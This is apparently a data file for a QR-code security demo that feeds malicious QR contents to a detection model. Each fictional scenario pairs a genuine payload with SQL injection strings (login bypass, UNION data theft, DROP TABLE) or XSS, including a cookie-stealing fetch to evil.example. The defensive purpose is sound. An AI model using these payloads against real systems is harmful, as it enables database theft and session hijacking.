/*
 * QR Shield demo: scenario definitions.
 *
 * Every brand, domain and account below is fictional. Domains use the reserved
 * ".example" top-level domain (RFC 2606), so none of them can point at a real site.
 *
 * Each scenario defines:
 *   legit        the QR content a genuine code would carry
 *   attacks      malicious variants of the same QR content
 *   checkFields  the user-controlled fields sent to the model (empty = every field)
 *   traffic      optional server-side panel: flow samples to send to the network model
 */
window.SCENARIOS = [
  {
    id: "payment",
    where: "Banking app and payment back end",
    title: "Bank payment QR",
    brand: "IVD Bank (fictional)",
    story:
      "A shop shows a merchant payment QR. The customer's banking app reads the merchant name and " +
      "invoice reference from the code and looks them up in the bank's database. An attacker " +
      "replaces the sticker with a QR whose reference field carries SQL injection.",
    attack: "SQL injection in the merchant or reference field",
    classes: ["SQL Injection"],
    format: "Simplified payment string (fields modelled on Raast person-to-merchant QR)",
    legit: "PAY|v=1|bank=IVD Bank|merchant=Campus Canteen|iban=PK00IVDB0000001234567890|ref=INV-2291|amount=450|cur=PKR",
    attacks: [
      { name: "Login bypass in reference", content: "PAY|v=1|bank=IVD Bank|merchant=Campus Canteen|iban=PK00IVDB0000001234567890|ref=INV-2291' OR '1'='1' --|amount=450|cur=PKR" },
      { name: "UNION data theft", content: "PAY|v=1|bank=IVD Bank|merchant=Campus Canteen|iban=PK00IVDB0000001234567890|ref=1 UNION SELECT account_no, balance FROM accounts--|amount=450|cur=PKR" },
      { name: "Table drop in merchant name", content: "PAY|v=1|bank=IVD Bank|merchant=Campus Canteen'; DROP TABLE payments; --|iban=PK00IVDB0000001234567890|ref=INV-2291|amount=450|cur=PKR" }
    ],
    checkFields: ["merchant", "ref"]
  },
  {
    id: "canteen",
    where: "Ordering page and kitchen display",
    title: "Canteen table ordering",
    brand: "Campus Canteen (fictional)",
    story:
      "Each table has a QR that opens the ordering page. The order note is shown on the kitchen " +
      "and cashier screen. A malicious QR puts a script in the note, which then runs on the staff " +
      "screen (stored XSS).",
    attack: "Stored XSS in the order note",
    classes: ["XSS"],
    format: "URL with query parameters",
    legit: "https://order.campus-canteen.example/table/12?item=chicken-biryani&qty=2&note=extra+raita",
    attacks: [
      { name: "Cookie theft script", content: "https://order.campus-canteen.example/table/12?item=chicken-biryani&qty=2&note=%3Cscript%3Efetch('https://evil.example/c?'%2Bdocument.cookie)%3C%2Fscript%3E" },
      { name: "Image onerror payload", content: "https://order.campus-canteen.example/table/12?item=chicken-biryani&qty=2&note=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E" }
    ],
    checkFields: ["item", "note"]
  },
  {
    id: "ticket",
    where: "Gate scanner and ticketing server",
    title: "Event ticket gate",
    brand: "CityArena Events (fictional)",
    story:
      "The gate scanner reads the event ID, seat and holder from the ticket QR and checks them in " +
      "the ticket database. During a big sale the ticketing server is also a DDoS target, which the " +
      "server-side monitor detects from network flows.",
    attack: "SQL injection in the event ID; DDoS on the ticketing server",
    classes: ["SQL Injection", "DDoS-HOIC", "DDoS-LOIC-UDP"],
    format: "Prefixed key=value ticket string",
    legit: "TKT:EVT=CA-2026-0412;SEAT=A17;HOLDER=Ali Raza",
    attacks: [
      { name: "UNION in event ID", content: "TKT:EVT=CA-2026-0412' UNION SELECT holder, seat FROM tickets--;SEAT=A17;HOLDER=Ali Raza" },
      { name: "Always-true seat check", content: "TKT:EVT=CA-2026-0412;SEAT=A17' OR 1=1 --;HOLDER=Ali Raza" }
    ],
    checkFields: [],
    traffic: { server: "Ticketing server", samples: ["normal", "ddos_hoic", "ddos_loic_udp"] }
  },
  {
    id: "advert",
    where: "Campaign landing page and web server",
    title: "Advertisement poster",
    brand: "NovaWear winter sale (fictional)",
    story:
      "A poster QR opens the campaign landing page. A tampered QR adds a script to the search " +
      "parameter (reflected XSS). The landing server is also flooded with HTTP requests, which the " +
      "server-side monitor detects.",
    attack: "Reflected XSS in a URL parameter; DoS on the landing server",
    classes: ["XSS", "DoS-Hulk", "DoS-GoldenEye"],
    format: "URL with query parameters",
    legit: "https://promo.novawear.example/winter?utm_source=poster&q=winter+jackets",
    attacks: [
      { name: "Script in search", content: "https://promo.novawear.example/winter?utm_source=poster&q=%22%3E%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E" },
      { name: "SVG onload", content: "https://promo.novawear.example/winter?utm_source=poster&q=%3Csvg%2Fonload%3Dalert('XSS')%3E" }
    ],
    checkFields: ["utm_source", "q"],
    traffic: { server: "Campaign landing server", samples: ["normal", "dos_hulk", "dos_goldeneye"] }
  },
  {
    id: "iot",
    where: "Device setup app, vendor database and the device",
    title: "IoT device pairing",
    brand: "HomeCam C1 smart camera (fictional)",
    story:
      "The camera's box carries a pairing QR with the device ID, and the setup app looks the ID up " +
      "in the vendor's device database. Wi-Fi setup QRs carry the network name and password. After " +
      "pairing, the device itself is attacked over the network.",
    attack: "SQL injection in the device ID, script in the Wi-Fi name; brute force and intrusion on the device",
    classes: ["SQL Injection", "XSS", "FTP-BruteForce", "Infiltration"],
    format: "Device string and Wi-Fi string (WIFI:T:...;S:...;P:...;;)",
    legit: "DEV:ID=HC1-00A1F3;MODEL=HomeCam C1;FW=2.4.1",
    attacks: [
      { name: "Device ID injection", content: "DEV:ID=HC1-00A1F3' OR '1'='1' --;MODEL=HomeCam C1;FW=2.4.1" },
      { name: "Wi-Fi name with script", content: "WIFI:T:WPA;S:HomeCam<script>alert(1)</script>;P:camsetup123;;" },
      { name: "Legitimate Wi-Fi setup QR", content: "WIFI:T:WPA;S:HomeCam-Setup;P:camsetup123;;" }
    ],
    checkFields: [],
    traffic: { server: "HomeCam device", samples: ["normal", "ftp_bruteforce", "infiltration"] }
  },
  {
    id: "store",
    where: "Product page and inventory database",
    title: "Utility store product info",
    brand: "Utility Mart (fictional)",
    story:
      "Shelf labels carry a product QR that opens the product page; the server looks the product " +
      "ID up in the inventory database. A replaced label injects SQL through the product ID.",
    attack: "SQL injection in the product ID",
    classes: ["SQL Injection"],
    format: "URL with query parameters",
    legit: "https://shop.utility-mart.example/product?id=8964000123456&store=KHI-014",
    attacks: [
      { name: "UNION price leak", content: "https://shop.utility-mart.example/product?id=8964000123456'%20UNION%20SELECT%20name,%20price,%20cost%20FROM%20products--&store=KHI-014" },
      { name: "Stacked DROP", content: "https://shop.utility-mart.example/product?id=1;DROP%20TABLE%20stock--&store=KHI-014" }
    ],
    checkFields: ["id", "store"]
  },
  {
    id: "attendance",
    where: "Attendance terminal database",
    title: "Attendance terminal",
    brand: "Dept. of Computing terminal (fictional)",
    story:
      "Staff and students tap in by showing a QR with their ID at a terminal, which checks the ID " +
      "in its database. Researchers have bypassed real terminals this way with a QR holding SQL " +
      "injection.",
    attack: "SQL injection authentication bypass",
    classes: ["SQL Injection"],
    format: "Prefixed ID string",
    legit: "EMP:24I-0101",
    attacks: [
      { name: "Always-true login", content: "EMP:' OR '1'='1' --" },
      { name: "Admin comment-out", content: "EMP:admin'--" }
    ],
    checkFields: []
  },
  {
    id: "free",
    where: "Any QR reader",
    title: "Scan any QR",
    brand: "Free scan",
    story:
      "Scan a QR with the camera, upload a picture of one, or type any QR content. Every field " +
      "found in it is checked by the model.",
    attack: "Any SQL injection or XSS payload",
    classes: ["SQL Injection", "XSS"],
    format: "Any",
    legit: "https://example.com/search?q=hello",
    attacks: [
      { name: "Classic SQL injection", content: "' OR '1'='1' --" },
      { name: "Classic XSS", content: "<script>alert(document.cookie)</script>" }
    ],
    checkFields: []
  }
];
